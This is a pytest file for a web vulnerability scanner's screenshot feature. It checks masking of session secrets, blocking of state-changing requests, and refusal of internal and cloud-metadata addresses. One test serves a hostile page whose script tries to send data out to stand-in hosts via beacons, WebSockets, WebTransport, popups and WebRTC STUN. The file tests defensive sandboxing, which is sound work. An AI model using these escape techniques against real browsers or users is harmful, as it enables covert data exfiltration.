import http.server
import re
import socket
import threading
import time

import pytest

from ktscan import screenshots
from ktscan.checks import CHECKS, Context
from ktscan.issues import make
from ktscan.net import Client, OutOfScope, Session, Stopped, parse_target
from test_core import STRIPE, Weak, serve  # noqa: F401


@pytest.fixture
def drawn(monkeypatch):
    """The HTML behind each image, so tests can read what an image says."""
    pages = []
    draw = screenshots._Camera._draw

    def record(self, url, when, content):
        pages.append((url, when, content))
        return draw(self, url, when, content)
    monkeypatch.setattr(screenshots._Camera, "_draw", record)
    return pages


def context(url, session=Session(), found=None):
    log = []
    ctx = Context(Client(parse_target(url), session, rate=1000), (found if found is not None else []).append,
                  log.append)
    ctx.messages = log
    return ctx


def test_every_issue_gets_an_image(serve, drawn):
    found, images = [], []
    session = Session.parse("sid=mysessionsecret")
    ctx = context(serve(Weak), session, found)
    for _, check in CHECKS:
        check(ctx)
    found.append(make("outdated", ctx.target.url, "jQuery 3.4.1 was detected. The latest is 3.7.1.", "test"))
    found.append(make("eol", ctx.target.url, "PHP 5.6.1 was detected.\n" + "CVE\n" * 100, "test"))
    found.append(make("eol", ctx.target.url, "Nginx 9.9.9 was detected.", "test"))
    screenshots.take(ctx, found, lambda finding, image: images.append((finding, image)), "2026-01-01 10:00:00")
    assert len(images) == len(found) == len(drawn), ctx.messages
    assert all(image.startswith(b"\x89PNG") for _, image in images)
    text = repr(drawn)
    assert "supersecretvalue" not in text and "mysessionsecret" not in text  # the tester's own logins
    by_kind = {finding.kind: page for (finding, _), page in zip(images, drawn)}
    assert "<img" in by_kind["listing"][2] and by_kind["listing"][0].endswith("/static/")
    assert "<img" in by_kind["exposed-env"][2] and by_kind["exposed-env"][0].endswith("/.env")
    assert f"<mark>{STRIPE}</mark>" in by_kind["leaked-key"][2]
    assert re.search(r"/[0-9a-f]{16}$", by_kind["error-trace"][0])
    assert "<mark>Set-Cookie: sid=[value hidden]; Path=/</mark>" in by_kind["cookie-httponly"][2]
    assert "Captured" in by_kind["cookie-httponly"][1] and "scan started 2026" in by_kind["cors-credentials"][1]
    jquery, php, nginx = drawn[-3:]
    assert jquery[0].endswith("/static/app.js") and "<mark>jQuery v3.4.1</mark>" in jquery[2]
    assert "<mark>X-Powered-By: PHP/5.6.1</mark>" in php[2] and php[2].count("CVE") == 14
    assert "<mark>" not in nginx[2]  # nothing on the site shows it, so nothing is claimed


def test_browser_loads_outside_content_but_cannot_go_around_the_app(serve, drawn):
    """A hostile page tries every way out. Only plain content may be fetched, without the login."""
    hits = []

    def listen(kind):
        sock = socket.socket(socket.AF_INET, kind)
        sock.bind(("127.0.0.2", 0))
        if kind == socket.SOCK_STREAM:
            sock.listen()

        def run():
            while True:
                try:
                    hits.append(sock.accept()[1] if kind == socket.SOCK_STREAM else sock.recv(99))
                except OSError:
                    return
        threading.Thread(target=run, daemon=True).start()
        return sock
    tcp, udp = listen(socket.SOCK_STREAM), listen(socket.SOCK_DGRAM)
    out = "http://127.0.0.2:%d" % tcp.getsockname()[1]
    ice = "127.0.0.2:%d" % udp.getsockname()[1]
    seen, outside = [], []

    class Outside(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            outside.append((self.command, self.path, self.headers["Cookie"], "ktscan" in self.headers["User-Agent"]))
            self.send_response(302 if self.path == "/moved" else 200)
            self.send_header("Location", "/image")
            self.end_headers()
        do_POST = do_GET

        def log_message(self, *args):
            pass
    cdn = serve(Outside).replace("127.0.0.1", "localhost")  # another host name, so not the target

    class Hostile(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            seen.append((self.command, self.path))
            if self.path.startswith("/poll"):
                return time.sleep(6)
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(f"""<link rel=stylesheet href=/reset.css><link rel=preconnect href="{out}">
                <img src="{cdn}moved"><iframe src="{cdn}frame"></iframe><p>mysessionsecret</p><script>
                for (const go of [
                    () => fetch('/post', {{method: 'POST'}}), () => fetch('/logout'),
                    () => fetch('/poll?1').catch(() => fetch('/poll?2')),
                    () => navigator.sendBeacon('{cdn}beacon', 'x'), () => new WebSocket('ws' + '{out}'.slice(4)),
                    () => new WebSocket('ws://' + location.host + '/socket'), () => window.open('{out}/w'),
                    () => new WebTransport('https://{ice}/t'),
                    () => {{ const p = new RTCPeerConnection({{iceServers: [{{urls: 'stun:{ice}'}}]}});
                             p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); }},
                ]) try {{ go() }} catch (e) {{}}
                </script>""".encode())
        do_POST = do_GET

        def log_message(self, *args):
            pass
    url = serve(Hostile)
    ctx, images = context(url, Session.parse("sid=mysessionsecret")), []
    started = time.monotonic()
    screenshots.take(ctx, [make("no-https", url, "x", "test")], lambda *shot: images.append(shot), "")
    assert time.monotonic() - started < 7  # one wait for the address that hangs, not two
    tcp.close(), udp.close()
    assert len(images) == 1 and "requests that could change data were blocked" in drawn[0][1]
    assert not hits
    assert set(outside) == {("GET", path, None, True) for path in ("/moved", "/image", "/frame")}
    assert set(seen) == {("GET", "/"), ("GET", "/reset.css"), ("GET", "/poll?1")}


def test_stop_and_missing_browser(serve, monkeypatch):
    ctx = context(serve(Weak))
    finding = make("no-https", ctx.target.url, "x", "test")
    ctx.client.stop.set()
    with pytest.raises(Stopped):
        screenshots.take(ctx, [finding], None, "")
    monkeypatch.setattr(screenshots, "BROWSERS", ())
    with pytest.raises(screenshots.ScreenshotError, match="install.sh"):
        screenshots.take(ctx, [finding], None, "")


def test_public_site_cannot_show_the_testers_network():
    camera = object.__new__(screenshots._Camera)
    camera.ctx, camera.outside = context("http://93.184.216.34/"), {}
    for url in ("http://127.0.0.1:1/", "http://10.0.0.1/", "http://localhost/", "http://169.254.169.254/"):
        with pytest.raises(OutOfScope):
            camera._fetch(url)
